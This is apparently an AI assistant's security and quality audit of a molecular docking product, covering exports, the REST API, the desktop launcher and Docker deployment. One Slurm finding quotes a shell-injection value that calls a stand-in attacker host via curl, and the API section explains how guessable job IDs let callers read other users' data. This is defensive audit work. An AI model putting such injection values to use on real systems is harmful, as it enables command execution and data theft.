| P7-007 [FIXED v2026-07-07 — Tier 2 B7 / Batch 20] | **High** | Customer | Bad science | **Confirmed:** Publication heatmap y-axis/cbar labeled “Binding Affinity (ΔG, kcal/mol)” (publication_plots L159, L224) despite limitations doc stating Vina/GNINA scores are approximate ranking proxies, not calibrated affinities (SCIENTIFIC_LIMITATIONS L7–8). | Relabel axes/cbar as “Docking score (kcal/mol, heuristic)” and add figure caption text with the non-calibrated disclaimer. | `publication_plots.py` L159, L224; `SCIENTIFIC_LIMITATIONS.md` L7–8 | Yes |
| P7-008 [FIXED v2026-07-07 — Tier 2 B7] | **Medium** | Both | Audit trail | **Confirmed:** PDF records generation timestamp (L82) and optional manifest random seed (L83–98), but no Arene Docking version, Vina/GNINA/RDKit versions, license tier, or `run_id` when `view_scope="all"`. Doc claims “Software versions … recorded in … PDF export when available” (SCIENTIFIC_LIMITATIONS L31–32) — not implemented. | Write manifest `run_id`, tool versions, tier, and export timestamp (with timezone) into PDF header and CSV metadata row/sheet. | `pdf_export.py` L82–98; `report_export.py` L235–263; `SCIENTIFIC_LIMITATIONS.md` L31–32 | Yes |
| P7-009 [FIXED v2026-07-07 — Tier 2 B7] | **Medium** | Both | Audit trail | **Confirmed:** CSV/Excel exports (`export_csv_bytes`, `export_excel_bytes`, `save_export_files`) contain result rows including `run_id` but no file-level generation timestamp, software version, or tier stamp. | Add export metadata (generated_at, tier, app version) as leading comment row, second sheet, or sidecar JSON. | `report_export.py` L235–263 | Yes |
| P7-010 [FIXED v2026-07-07 — Tier 2 B7] | **High** | Customer | Bug | **Confirmed:** ChimeraX portable scripts hardcode `../../../proteins/protonated/...` and `../../../proteins/raw/...` (L348–358) assuming default layout `results/visualizations/{target}/`. Custom `--output_dir` or non-standard workspace trees break relative paths; existence check (L349–350) is relative to `target_vis_dir`, not project root. | Compute relatives from `rel()` project root to actual receptor/raw/ligand paths, or embed absolute paths with a portable-root comment. | `chimerax_export.py` L280–283, L348–358 | Yes |
| P7-011 [FIXED v2026-07-07 — Tier 2 B7] | **Medium** | Customer | Bug | **Confirmed:** `extract_ligand_only()` treats any MODEL line containing substring `"1"` as model 1 (L127–130), so `MODEL 10` mis-identifies; always exports first parsed model only with no tie to ranked/best pose documented in limitations (pose 1 assumption, SCIENTIFIC_LIMITATIONS L48). | Parse model number numerically (`split()`), default to best-ranked pose file from screening CSV, document pose index in output filenames. | `chimerax_export.py` L121–141, L337–339; `SCIENTIFIC_LIMITATIONS.md` L48 | Yes |
| P7-012 [FIXED v2026-07-07 — Tier 2 B7] | **Medium** | Customer | Bug | **Risk:** Ligand stem parsing `pose_stem.replace(f"_{target_name}_docked", "")` (L326) fails for filenames not matching `{compound}_{target}_docked`; `compound_name` becomes wrong and breaks ligand selection/filtering. | Derive compound name from screening CSV or a documented filename regex shared with the docking writer. | `chimerax_export.py` L325–327 | Yes |
| P7-013 `[FIXED v2026-07-09 — Batch 26]` | **Medium** | Vendor | Bug | **Risk:** `sanitize_environment()` strips `/usr/lib/wsl` from PATH/LD_LIBRARY_PATH and forces llvmpipe (L104–117), tuned for WSL headless ChimeraX. In Docker/desktop Linux this may hide ChimeraX, break GPU/offscreen libs, or pick wrong `obabel`. | Gate WSL-specific sanitization on platform detection; allow override env var for container vs desktop paths. | `chimerax_export.py` L91–117, L255–260 | Yes |
| P7-014 `[FIXED v2026-07-09 — Batch 26]` | **Medium** | Vendor | Bug | **Confirmed:** `success_runs` increments when `.cxc` is written (L369), before headless render success (L388–396). CLI logs “success/total” that overstates rendered PNG count. | Increment success only after PNG exists and is non-empty, or return separate counts for scripts vs renders. | `chimerax_export.py` L292–293, L369, L416 | Yes |
| P7-015 `[ALREADY OK — verified 2026-07-09]` | **Medium** | Customer | Bug | **Risk:** PDF embedded figures pick first glob match under `figures/` and `results/plots/` (L115–116) with no `view_scope`/run filtering; scoped PDFs may embed stale figures from another run. | Resolve figure paths from manifest or run-scoped plot directory keyed by `run_id`. | `pdf_export.py` L112–124 | Yes |
| P7-016 `[FIXED v2026-07-09 — Batch 26]` | **Medium** | Customer | Bad science | **Risk:** Publication ADMET table figure omits hERG/CYP/logS and does not label Lipinski/QED as triage heuristics (L239–276), inconsistent with limitations doc and CSV `heuristic_*` columns. | Extend table or caption with heuristic ADMET fields and explicit “rule-based triage, not DMPK prediction” note. | `publication_plots.py` L239–276; `SCIENTIFIC_LIMITATIONS.md` L19–21 | Yes |
| P7-017 `[ALREADY OK — verified 2026-07-09]` | **Low** | Vendor | Test gap | **Confirmed:** PDF tests assert only `%PDF` magic and byte length (test_pdf_export L60–61, L75, L109); mock dataframe omits ADMET heuristic columns, so P7-004 would not fail CI. | Parse PDF text (or golden snapshot) asserting ADMET values, disclaimer block, run_id, and band labeling. | `tests/test_pdf_export.py` L56–61, L31–54 | Yes |
| P7-018 `[ALREADY OK — verified 2026-07-09]` | **Low** | Vendor | Test gap | **Confirmed:** Methods tests cover GNINA mention and seed string only (test_methods_export L8–35); no manifest-vs-config regression, disclaimer presence, or hardcoded-claim guards. | Add fixture manifest + altered config proving exported methods match manifest; assert limitations snippet present. | `tests/test_methods_export.py` L8–35 | Yes |
| P7-019 | **Low** | Vendor | Test gap | **Confirmed:** Report tests validate merge/scoping (test_report_export) but not export metadata, tier column gating, or CSV content beyond a few fields; no tests for chimerax paths, MODEL parsing, or publication plot axis labels. | Add chimerax path tests with custom `output_dir`, publication label assertions, and export metadata checks. | `tests/test_report_export.py`; no chimerax/publication tests in tagged files | Yes |

---

## Phase 7 Top Must-Fix

1. **P7-004** — PDF ADMET column name mismatch silently drops hERG/CYP/logS in customer-facing PDFs.
2. **P7-005** — No scientific disclaimers in any publication export; scores/ADMET/PLIP can be misread as validated measurements.
3. **P7-001** — Methods paragraph describes current config, not the executed run manifest.
4. **P7-007** — Publication figures label Vina scores as “Binding Affinity (ΔG)”, contradicting documented limitations.
5. **P7-010** — ChimeraX relative paths break under custom output directories / non-default layouts.

---

## Open Questions

1. Is `build_methods_paragraph()` intended for **manuscript Methods** (must be manifest-accurate) or **generic product description** (current config acceptable)? No API in tagged files selects a run.
2. Should disclaimers be **verbatim** from `SCIENTIFIC_LIMITATIONS.md`, **tier-aware** (Academic vs Pro PLIP pose count, L26–27), or a shorter publisher-friendly footnote?
3. What is the **canonical docked-pose filename pattern** (`{ligand}_{target}_docked` vs other)? ChimeraX parsing assumes one pattern; mismatch scope is unknown from tagged files alone.
4. For PDF audit trail, should `view_scope="all"` still print **latest `run_id`** and a “multi-run aggregate” warning, or refuse mixed-run PDF export?
5. Are ChimeraX `.cxc` scripts expected to run **only** on the customer workstation (relative paths OK) or also inside **Docker/WSL CI** (needs absolute/portable path strategy)?

I have all the data. Here is the full Phase 8 audit.

---

## Phase 8 Audit — REST API, Batch Queue, Cloud Job Submission

**Docker test run:** 8 FAILED / 34 passed  
**Health check (localhost:8000):** HTTP `000` — API not reachable in this environment

---

### Findings Table

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|----|----------|----------|------|---------|---------------------|-------|-------------|
| **P8-01** `[FIXED — re-verified 2026-07-07, Batch 17]` | **Critical** | Vendor | Bugs / Regression | **8 confirmed test failures.** `POST /jobs` defaults to `validate: true` (`DockJobRequestModel`, `server.py:67`), but 8 existing test fixtures neither pass `"validate": false` nor mock `validate_pipeline_config`. Every job submission hits real dry-run validation → pipeline config missing → 400. Affects: `test_submit_job_returns_queued`, `test_submit_job_with_valid_api_key`, `test_api_job_uses_station_workspace`, `test_sequential_api_jobs_get_distinct_job_ids`, `test_api_job_failed_status_from_outcome`, `test_api_job_completed_with_errors`, `test_api_station_not_leaked_between_jobs`, `test_async_worker_enqueues_job`. | All affected tests must either add `"validate": false` to their payloads or mock `validate_pipeline_config` to return `DryRunResult(ok=True)`. | `tests/test_api_server.py:79–440`, `src/docking_pro/api/server.py:66` | — (these ARE the failing tests) |
| **P8-02** `[FIXED — re-verified 2026-07-07, Batch 17]` | **High** | Customer / Both | Security | **No API authentication by default; opt-in rather than opt-out.** `_verify_api_key()` only enforces auth when `DOCKING_PRO_API_KEY` is set or `DOCKING_PRO_API_REQUIRE_KEY=1` (or `is_production_deploy()` returns true). On a plain Pro/Enterprise install without those vars, anyone on the network can submit unlimited docking jobs. A `WARNING` is logged (`server.py:447–449`) but the server continues unauthenticated. | Flip the default: require `DOCKING_PRO_API_KEY` on Pro/Enterprise tier unconditionally (fail 503 at startup, not at request time, if the key is not configured). | `src/docking_pro/api/server.py:150–174, 439–453` | Test that Pro-tier API with no key configured rejects job POSTs at startup |
| **P8-03** `[FIXED — re-verified 2026-07-07, Batch 17, see note below]` | **High** | Customer / Both | Security | **No rate limiting on any endpoint.** `POST /jobs`, `GET /jobs/{id}/events` (1-hour SSE stream), and screening results are completely unbounded. A single client can exhaust the worker queue, memory, and disk. | Add a per-IP or per-API-key request rate limit via a FastAPI middleware (e.g. `slowapi`). The SSE endpoint should additionally enforce a per-job-id connection limit. | `src/docking_pro/api/server.py:494–665` | Test that rapid POST /jobs returns 429 after threshold |
| **P8-04** `[FIXED — predates this pass (Batch 15), re-verified 2026-07-07]` | **High** | Customer / Both | Security | **IDOR — no job ownership scoping.** `GET /jobs/{job_id}`, `/results`, `/results/screening`, `/events` accept any arbitrary `job_id` string with no ownership or tenant check. Any authenticated caller can enumerate and exfiltrate another user's job data (SMILES, results, run metadata) simply by probing job IDs. Combined with P8-05's reduced entropy this is directly exploitable. | Associate each job with the submitting API key (or a tenant token) and validate ownership on every read endpoint; return 404 (not 403) to avoid confirming existence. | `src/docking_pro/api/server.py:498–664` | Yes — test that key-A cannot read jobs submitted by key-B |
| **P8-05** `[FIXED v2026-07-07 — Tier 2 B5 / Batch 15]` | **Medium** | Customer / Both | Security | **Truncated job ID — only 48 bits of entropy.** `job_id = str(uuid.uuid4())[:12]` (line 565) takes the first 12 hex chars from a UUID4 (48 bits), discarding the remaining 74 bits. Birthday collision probability for 10k active jobs is ~1-in-10⁸. Combined with IDOR (P8-04), an attacker polling `/jobs/` can enumerate all live jobs with ~4M guesses. | Use the full `str(uuid.uuid4())` (128-bit, 122 effective) as the job_id, or use `secrets.token_hex(20)`. | `src/docking_pro/api/server.py:565` | Yes — assert `len(job_id) >= 32` in submit test |
| **P8-06** `[FIXED v2026-07-07 — Tier 2 B5 / Batch 21]` | **Medium** | Vendor | Security / Reliability | **FIXED (re-audited Batch 21)** — a prior `shlex.quote()` fix was incomplete because the quoted tokens were embedded inside an outer double-quoted `echo "..."` string, which does not re-escape a literal `"` in the payload; moved the quoted segments outside the double-quoted literal text so they concatenate as separate shell words. See "Batch 21" section near end of file for full evidence and the added regression test. Original finding text (historical): **Slurm script: `project_name` and `receptor_name` are interpolated into `echo` lines without shell-escaping.** `_slurm_script()` lines 90–91 use raw f-string `{project_name}` and `{receptor_name}` in bash `echo` statements inside a `set -euo pipefail` script. A value like `$(curl attacker.com)` or containing a backtick would execute arbitrary commands at sbatch time. `receptor_name` is correctly `shlex.quote`'d on line 96 for the Python call but NOT for line 91's echo. | Wrap both `project_name` and `receptor_name` in `shlex.quote()` in the `echo` lines, or move them to a HEREDOC with all variable expansion disabled. | `src/docking_pro/cloud/job_submitter.py:90–91` | Yes — test that `project_name="$(id)"` does not expand |
| **P8-07** `[FIXED — re-verified 2026-07-07, Batch 17]` | **Medium** | Vendor | Bugs | **Pydantic `validate` field shadows `BaseModel.validate`.** `DockJobRequestModel` declares `validate: bool` which conflicts with the Pydantic v2 internal `BaseModel.validate()` classmethod. Python emits `UserWarning: Field name "validate" shadows an attribute in parent "BaseModel"` on every startup (confirmed in test output). Behavior may silently break on future Pydantic v2 minor bumps. | Rename the request field to `run_validation: bool` or `preflight: bool` and update callers accordingly. | `src/docking_pro/api/server.py:66`, `tests/test_api_server.py:462–476` | Yes — assert no UserWarning on app creation |
| **P8-08** `[FIXED v2026-07-07 — Tier 2 B5]` | **Medium** | Vendor | Reliability | **`_queue_position()` releases `_jobs_lock` before checking membership.** Lines 97–105: the lock is held only while building `queued[]`; the subsequent `if job_id not in queued` and `.index()` calls run outside the lock. A concurrent dequeue between the two operations returns a stale/wrong position. | Move the full body of `_queue_position` inside a single `with _jobs_lock:` block. | `src/docking_pro/api/server.py:96–105` | Yes — concurrent test showing position is always ≤ queue length |
| **P8-09** `[FIXED v2026-07-07 — Tier 2 B11]` | **Medium** | Vendor | Reliability | **`job_store.py` does a full file read+write on every `upsert_job` call — unbounded growth, O(n) per update.** Every status transition (queued → running → completed) calls `upsert_job` → `load_jobs()` → `save_jobs()`, reading and writing the entire `.api_jobs.json`. No TTL, purge, or rotation: the file grows forever. At 10k completed jobs with full SMILES payloads the writes become noticeably slow and the file grows to tens of MB. | Add a job TTL eviction pass (e.g., prune jobs completed >7 days ago) inside `save_jobs`; or switch to SQLite for O(1) single-record writes. | `src/docking_pro/api/job_store.py:34–47` | Yes — test that 10k upserts complete in <1 s |
| **P8-10** `[FIXED v2026-07-07 — Tier 2 B13]` | **Low** | Customer | Docs mismatch | **`API_QUICKSTART.md` incorrectly states `/health` always returns `tier`.** Section 2 says: "Expected: JSON with `"status": "ok"` and tier name." But tier is only included when `DOCKING_PRO_HEALTH_SHOW_TIER=1` (off by default). `test_health_endpoint` explicitly asserts `assert "tier" not in body`. Integrators who test the health response shape against the docs will fail. | Amend docs to read: "Returns `{"status": "ok"}`; tier is additionally returned when `DOCKING_PRO_HEALTH_SHOW_TIER=1` is set." | `docs/API_QUICKSTART.md:39`, `src/docking_pro/api/server.py:427–436` | — (existing test already covers this) |
| **P8-11** `[FIXED v2026-07-07 — Tier 2 B13]` | **Low** | Vendor | Docs mismatch | **`DOCKING_PRO_API_REDACT_JOBS` env var is undocumented.** `server.py:84` honours `DOCKING_PRO_API_REDACT_JOBS=1` to strip SMILES from `/jobs/{id}` responses (GDPR / IP-protection feature), but it is not mentioned anywhere in `API_QUICKSTART.md` or any other user-facing doc. Enterprise customers handling proprietary chemical libraries will miss this option. | Add a "Privacy / SMILES redaction" section to `API_QUICKSTART.md` documenting `DOCKING_PRO_API_REDACT_JOBS`. | `src/docking_pro/api/server.py:84–93`, `docs/API_QUICKSTART.md` | No |
| **P8-12** | **Low** | Vendor | Test coverage | **No test for `poll_aws_batch_job` FAILED/CANCELLED branch.** `test_aws_batch.py` covers SUCCEEDED and the stub-without-config path, but has no test for `aws_status in {"FAILED", "CANCELLED"}` (line 151 `aws_batch.py`). The `statusReason` extraction logic on line 152 has a subtle nested-dict branch that has never been exercised. | Add a test passing `{"status": "FAILED", "statusReason": {"statusReason": "OOM"}}` and `"CANCELLED"` and assert `result["status"] == "failed"`. | `tests/test_aws_batch.py`, `src/docking_pro/cloud/aws_batch.py:151–153` | Yes |
| **P8-13** `[FIXED v2026-07-07 — Batch 14]` | **Low** | Vendor | Cloud / Ops | **AWS Batch container receives only 2 injected env vars; tier and license vars not forwarded.** `submit_aws_batch_job` injects only `DOCKING_PRO_BATCH_S3_PREFIX` and `DOCKING_PRO_AWS_S3_BUCKET` into the container override (`aws_batch.py:84–88`). If the ECS task definition does not separately declare `DOCKING_PRO_TIER=enterprise`, the batch container starts in Academic tier and any tier guard inside the pipeline will reject the run silently. | Document required task-definition env vars (at minimum `DOCKING_PRO_TIER`, any license vars) in the AWS deployment guide; optionally forward them explicitly from the submitter. | `src/docking_pro/cloud/aws_batch.py:84–88` | Yes — unit test that enterprise tier var is forwarded |

---

### pytest Summary

```
FAILED tests/test_api_server.py::test_submit_job_with_valid_api_key
FAILED tests/test_api_server.py::test_submit_job_returns_queued
FAILED tests/test_api_server.py::test_api_job_uses_station_workspace
FAILED tests/test_api_server.py::test_sequential_api_jobs_get_distinct_job_ids
FAILED tests/test_api_server.py::test_api_job_failed_status_from_outcome
FAILED tests/test_api_server.py::test_api_job_completed_with_errors
FAILED tests/test_api_server.py::test_api_station_not_leaked_between_jobs
FAILED tests/test_api_server.py::test_async_worker_enqueues_job

8 failed, 34 passed   (all other suites pass)
```

**Root cause of all 8 failures:** `DockJobRequestModel.validate` defaults to `True` (`server.py:66`). Tests patch `_execute_job` or `run_pipeline` but not `validate_pipeline_config`. The real dry-run call finds no valid pipeline config in the test environment and returns `DryRunResult(errors=[...])` → `_validate_job_payload` returns `ok=False` → `POST /jobs` raises HTTP 400 before the patched function is ever reached.

---

## Phase 8 Top Must-Fix

| Priority | ID | Why |
|----------|----|-----|
| 1 | **P8-01** | 8 CI tests are broken — blocks any PR gate; must be fixed before shipping |
| 2 | **P8-02** | No default auth means any network-reachable client can submit docking jobs on a Pro/Enterprise deploy |
| 3 | **P8-04** | IDOR lets any caller read every other caller's SMILES, scores, and run metadata |
| 4 | **P8-06** | Slurm script injection via `project_name`/`receptor_name` can execute arbitrary commands on the HPC cluster at Enterprise tier |
| 5 | **P8-03** | No rate limiting means one client can monopolise the single-worker queue or crash the process with unbounded SSE connections |

---

## Open Questions

1. **P8-02 production path:** `is_production_deploy()` auto-enforces key requirement — what is the exact condition it checks? If it triggers on any Docker-deployed instance, the open-auth risk may be lower than it appears; audit that function in `license_manager.py`.

2. **Tenant model:** Is there an intended multi-tenant deployment scenario, or is the API always single-customer (one API key per instance)? If multi-tenant, P8-04 (IDOR) is critical not medium.

3. **Job store durability expectations:** Is `workspaces/.api_jobs.json` expected to survive container restarts (volume-mounted)? If not, the recovery path in `_recover_pending_jobs` is dead code in most Docker deployments.

4. **AWS Batch IAM design:** Is the compute environment expected to use an IAM task role (no explicit creds needed), or do operators inject `AWS_ACCESS_KEY_ID`/`AWS_SECRET_ACCESS_KEY`? Neither path is documented; clarify in deployment runbook.

5. **`validate: false` bypass surface:** `POST /jobs` with `validate: false` skips `_validate_job_payload` entirely. Is there any server-side minimum sanitisation of `receptor_info` / `ligands` payload size (e.g. max ligand count)? Nothing in the current code limits a single request to 1M SMILES strings.

# Phase 9 — Tauri Desktop Audit (Launch, Process Management, Quit)

**Scope:** Tagged files only. Shell monitors Docker via `std::process::Command`; Python/backend logic out of scope.

**Health-check model (summary):** Not fire-and-forget for UI load. `startup_sequence` polls Streamlit/API health (up to 90s prod / 180s dev) before `window.navigate()` to Streamlit. The window is shown immediately with the bundled splash (`desktop/index.html`). `docker compose up` runs only when health checks fail first (`need_compose` at `lib.rs:403-406`).

---

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|---|---|---|---|---|---|---|---|
| P9-001 `[FIXED v2026-07-09 — Batch 26]` | Medium | Customer | Reliability & ops | **Confirmed UX gap:** Main window is visible during startup, but there is no in-app progress beyond the static splash for up to 90s (prod) or 180s (dev). Health polling blocks navigation, not window creation (`lib.rs:84-88`, `397-417`; splash at `desktop/index.html:48-52`). | Add elapsed-time/status text on the splash or defer `show()` until the first health poll completes. | `desktop/src-tauri/src/lib.rs`, `desktop/index.html` | Yes — integration test asserting navigate happens only after mocked health OK |
| P9-002 [FIXED v2026-07-07 — Tier 2 B8] | High | Customer | Bugs & regressions | **Confirmed race:** Close handler runs on a detached thread (`lib.rs:72-79`) while `startup_sequence` continues uncancelled (`lib.rs:84-88`). User can choose “Stop services” during startup while the startup thread may still be in `docker_compose_up` or health wait, causing stop/start churn or confusing errors. | Share an `AtomicBool`/cancellation token; skip `compose up`/navigate if shutdown started; optionally join startup thread before `app.exit(0)`. | `desktop/src-tauri/src/lib.rs:68-88, 397-418` | Yes — simulate close during `compose up` and assert no second `up` after `down` |
| P9-003 `[ALREADY OK — verified 2026-07-09]` | Medium | Customer | Desktop & packaging | **Confirmed by design, undocumented:** Quit prompts “Stop services” vs “Leave running” (`lib.rs:429-438`). “Leave running” intentionally leaves Docker containers running; only `CloseRequested` triggers cleanup—no `RunEvent::Exit` handler (`lib.rs:93`). | Document quit behavior for customers; consider defaulting to “Stop services” on customer builds or persisting preference. | `desktop/src-tauri/src/lib.rs:68-81, 429-438`, `docs/DEV_DESKTOP.md` | Yes — manual/automated quit-path matrix (stop vs leave) |
| P9-004 [FIXED v2026-07-07 — Tier 2 B8] | High | Customer | Reliability & ops | **Confirmed orphan risk:** Force-kill (Task Manager, `kill -9`, OS logout) bypasses `CloseRequested`/`docker_compose_down` (`lib.rs:68-81`). Containers keep running with no cleanup hook. | Add `RunEvent::Exit`/`Drop` cleanup where feasible, and document `./stop-desktop.sh` as recovery (`stop-desktop.sh:11-12`). | `desktop/src-tauri/src/lib.rs:68-81, 93`, `stop-desktop.sh` | Yes — document + smoke: launch → force-kill → assert containers still up; `stop-desktop.sh` clears them |
| P9-005 [FIXED v2026-07-07 — Tier 2 B8] | Medium | Customer | Bugs & regressions | **Confirmed gap:** “Docker not running” gets a clear dialog (`lib.rs:297-300`), but **Docker missing/not on PATH** surfaces a raw OS error (`Could not run docker: …`, `lib.rs:292-293`). Customers may not recognize this as “install Docker Desktop”. | Branch on “command not found” / exit code and show the same guided message as the not-running case, with install link. | `desktop/src-tauri/src/lib.rs:287-301` | Yes — mock `docker` missing vs `docker info` failure |
| P9-006 [FIXED v2026-07-07 — Tier 2 B8] | Medium | Customer | Reliability & ops | **Confirmed partial coverage:** Port conflicts on `docker compose up` propagate Docker stderr via `run_command` (`lib.rs:312-317`)—usually clear. If port 8501 is held by a non-Streamlit process, health polling times out with a generic “Streamlit did not become ready” message (`lib.rs:374-395`)—no “port in use” hint. | Pre-flight check (`ss`/`netstat` or parse compose bind errors) and mention port 8501/8000 explicitly in timeout errors. | `desktop/src-tauri/src/lib.rs:374-395`, `docs/DEV_DESKTOP.md:97` | Yes — bind 8501 to a dummy server; assert error mentions port conflict |
| P9-007 [FIXED v2026-07-07 — Tier 2 B8] | Medium | Vendor | Desktop & packaging | **Risk:** `docker_compose_up` uses `--profile api` for licensed Pro/Enterprise tiers (`lib.rs:255-262`), but `docker_compose_down` omits it (`lib.rs:271-284`). Depending on Compose version/project state, API containers may not always be torn down with the UI stack. | Mirror `tier_requires_api()` in `docker_compose_down` (same `-f`, `--profile api` when needed). | `desktop/src-tauri/src/lib.rs:253-285` | Yes — Pro-tier fixture: up via desktop path, quit “Stop services”, assert API container removed |
| P9-008 `[FIXED v2026-07-09 — Batch 26]` | Medium | Vendor | Desktop & packaging | **Risk (security surface):** Capabilities grant `shell:allow-execute` and `shell:allow-spawn` without scoped commands (`default.json:10-11`), yet Docker is spawned via raw `std::process::Command` (`lib.rs:34-44`), not the shell plugin. Unused broad permissions expand WebView attack surface if Streamlit is compromised. | Drop `shell:allow-execute`/`allow-spawn` unless the frontend needs them; keep `shell:allow-open` only if used. | `desktop/src-tauri/capabilities/default.json`, `desktop/src-tauri/src/lib.rs:50` | No — static review of capabilities vs plugin usage |
| P9-009 `[FIXED v2026-07-09 — Batch 26]` | Low | Vendor | Docs & support debt | **Confirmed divergence:** `start-desktop.sh` falls back to PATH `docking-pro-desktop` and then `./start.sh` (`start-desktop.sh:14-27`); `start-desktop-dev.sh` skips PATH lookup and falls back to `./start.sh --desktop` (`start-desktop-dev.sh:14-22`). Dev/customer parity is inconsistent on Linux. | Align binary discovery logic between both scripts or document why dev omits PATH. | `start-desktop.sh`, `start-desktop-dev.sh` | Yes — shell test: only PATH binary present → customer finds it, dev does not |
| P9-010 [FIXED v2026-07-07 — Tier 2 B13] | Medium | Vendor | Docs & support debt | **Confirmed stale/incomplete:** `DEV_DESKTOP.md` is Windows/WSL-vendor-centric (hardcoded `.../home/amar/docking_pro_pipeline` at line 40; `.bat`/`.exe` workflow). It omits quit/orphan behavior, `stop-desktop.sh`, Linux `start-desktop-dev.sh`, and `scripts/verify_desktop_launch.sh`. Port-8501 fix points only to `link-desktop-to-wsl.ps1` (line 97). | Refresh doc with platform-neutral paths, quit/cleanup section, and Linux launcher steps. | `docs/DEV_DESKTOP.md` | No — doc review checklist |
| P9-011 | Low | Vendor | Reliability & ops | **Confirmed test gap:** `verify_desktop_launch.sh` validates compose + 90s health only—no Tauri binary, quit path, or dev 180s timeout (`verify_desktop_launch.sh:31-38` vs `lib.rs:19-20, 375-378`). CI can pass while desktop shell behavior regresses. | Extend verify script or add a separate desktop-shell smoke (mock health + assert startup_sequence contract). | `scripts/verify_desktop_launch.sh`, `desktop/src-tauri/src/lib.rs` | Yes — extend verify or add Rust unit tests for `need_compose` / timeout selection |
| P9-012 [FIXED v2026-07-07 — Tier 2 B8] | Low | Customer | Bugs & regressions | **Confirmed UX gap:** On startup failure, `show_error` is blocking but the app stays open on the splash (`lib.rs:85-87, 421-427`); user must manually close. No auto-exit after fatal error. | Call `app.exit(1)` after the error dialog, or offer a “Quit” button on the splash when startup fails. | `desktop/src-tauri/src/lib.rs:85-87, 421-427` | Yes — inject startup failure; assert process exits or shows quit affordance |
| P9-013 `[WONTFIX — no WebView :8000 API calls; CSP :8501 OK]` | Low | Customer | Desktop & packaging | **Risk:** CSP allows only port 8501 (`tauri.conf.json:26`); health checks hit 8000 from Rust (`lib.rs:18`), but any browser-side API calls to `:8000` from the WebView would be CSP-blocked on Pro tiers. | Add `http://127.0.0.1:8000` to CSP if the Streamlit UI calls the API directly from the WebView. | `desktop/src-tauri/tauri.conf.json:26`, `desktop/src-tauri/src/lib.rs:18` | Yes — Pro-tier E2E load with API fetch from WebView |
| P9-014 `[WONTFIX — keep docker ensure + compose fast-path]` | Low | Vendor | Desktop & packaging | **Opinion / positive:** `ensure_docker_available()` before compose (`lib.rs:254, 287-300`) and skip-compose when health already OK (`lib.rs:403-406`) match the doc claim “Stack already running → opens UI faster” (`DEV_DESKTOP.md:65`). | Keep; add metric/logging when fast-path is taken for support diagnostics. | `desktop/src-tauri/src/lib.rs:403-406`, `docs/DEV_DESKTOP.md:65` | Optional — log fast-path in dev builds |

---

## Phase 9 Top Must-Fix

1. **P9-002** — Cancel/join startup thread on quit to prevent compose stop/start races.
2. **P9-004** — Document force-kill recovery (`stop-desktop.sh`) and evaluate global exit cleanup for orphaned containers.
3. **P9-005** — Friendly “Docker not installed” dialog distinct from “Docker not running”.
4. **P9-006** — Explicit port-in-use detection or clearer timeout messaging for 8501/8000 conflicts.
5. **P9-010** — Update `DEV_DESKTOP.md` with quit behavior, Linux launchers, and non-hardcoded paths.

---

## Open Questions

1. **Pro-tier teardown:** Does `docker compose down` without `--profile api` reliably remove `docking-pro-api` containers in your pinned Compose version? (P9-007 needs runtime confirmation.)
2. **WebView API traffic:** Does the Streamlit UI call `http://127.0.0.1:8000` from the browser context, or only server-side? Determines whether P9-013 is a real customer bug or theoretical.
3. **Windows exe without env:** When customers launch `bin/Arene Docking.exe` directly (no `start-desktop.sh`), is `DOCKING_PRO_ROOT` always resolved via `dev-root.txt` / ancestor walk (`lib.rs:109-143`), or can install-root detection fail silently?
4. **Quit default:** Should customer builds default to stopping Docker on quit rather than “Leave running” (`lib.rs:434-437`)?
5. **CI scope:** Should `verify_desktop_launch.sh` become a required gate for desktop releases, or stay compose-only?

# Phase 10 Audit — Docker Deployment & Dev-vs-Customer Parity

## Test Execution Results

**Docker daemon was not reachable in this sandbox** (`dockerd` refuses to start: `chmod /var/lib/docker: operation not permitted` — a sandbox restriction I did not attempt to override since starting a system daemon is outside the read-only scope). Static/no-daemon checks were still run:

```
docker compose -f docker-compose.yml config --quiet && echo "dev compose OK"
→ dev compose OK   (exit 0, no errors)

docker compose -f docker-compose.customer.yml config --quiet && echo "customer compose OK"
→ customer compose OK   (exit 0, no errors)
```

Both compose files are syntactically valid YAML/Compose schema.

The requested `docker exec docking-pro python -m pytest tests/test_customer_deploy_boot.py tests/test_compose_resolver.py tests/test_docker_deps.py -q --tb=line -p no:cacheprovider` **could not be run** — no daemon, no container. As a substitute (not equivalent), I ran the same three files against the repo's local `.venv` (not the Docker image):

```
tests/test_compose_resolver.py .... (4 passed)
tests/test_customer_deploy_boot.py .... (4 passed)
tests/test_docker_deps.py FF (2 failed)
  FAILED test_prody_importable - ModuleNotFoundError: No module named 'prody'
  FAILED test_mk_prepare_receptor_on_path - AssertionError: assert None is not None
8 passed, 2 failed in 0.36s
```

This local run is **not** a substitute for the requested in-container run, but it directly corroborates P10-06 below (`prody` and the meeko script are Docker-only, not present in the environment built from `requirements.txt`). Pass/fail summary for the *requested* command: **NOT EXECUTED — Docker daemon unavailable in this environment.**

---

## Confirmed Bugs

| ID | Severity | Audience | Area | Finding | Fix (1–2 sentences) | Files | Test to add? |
|---|---|---|---|---|---|---|---|
| P10-01 [FIXED v2026-07-07 — Section A Batch 2] | Critical | Customer | Customer release blockers | `docker-compose.customer.yml` has no `build:` section (image-only), and `scripts/update-customer.sh:55` ships `docking-pro-image.tar` in the release folder — but `CUSTOMER_INSTALL.md`'s main "Step 2 — Start" flow (lines 20–45) never tells the customer to run `docker load -i docking-pro-image.tar`. `docker load` is only mentioned under the optional "GPU edition" (lines 67–82) and "Offline" (lines 86–100) sections. `start.sh` (lines 111–122) then prints "Using pre-built image (no compile step)" immediately followed by "Image ... not found — building once" and sets `--build`, which is a no-op for a build-less compose file — the real failure is `docker compose` attempting to pull a non-existent image from a registry. | Add an explicit, unconditional "`docker load -i docking-pro-image.tar`" step to Step 2 of `CUSTOMER_INSTALL.md`, and make `start.sh` detect the customer compose file + missing local image and print a `docker load` instruction instead of the misleading "building once" message. | CUSTOMER_INSTALL.md:20-45; start.sh:111-122; scripts/update-customer.sh:55 | Yes — a test that greps CUSTOMER_INSTALL.md's main install steps for `docker load`, and a start.sh unit/integration test asserting the correct warning text for the customer-compose+missing-image case. |
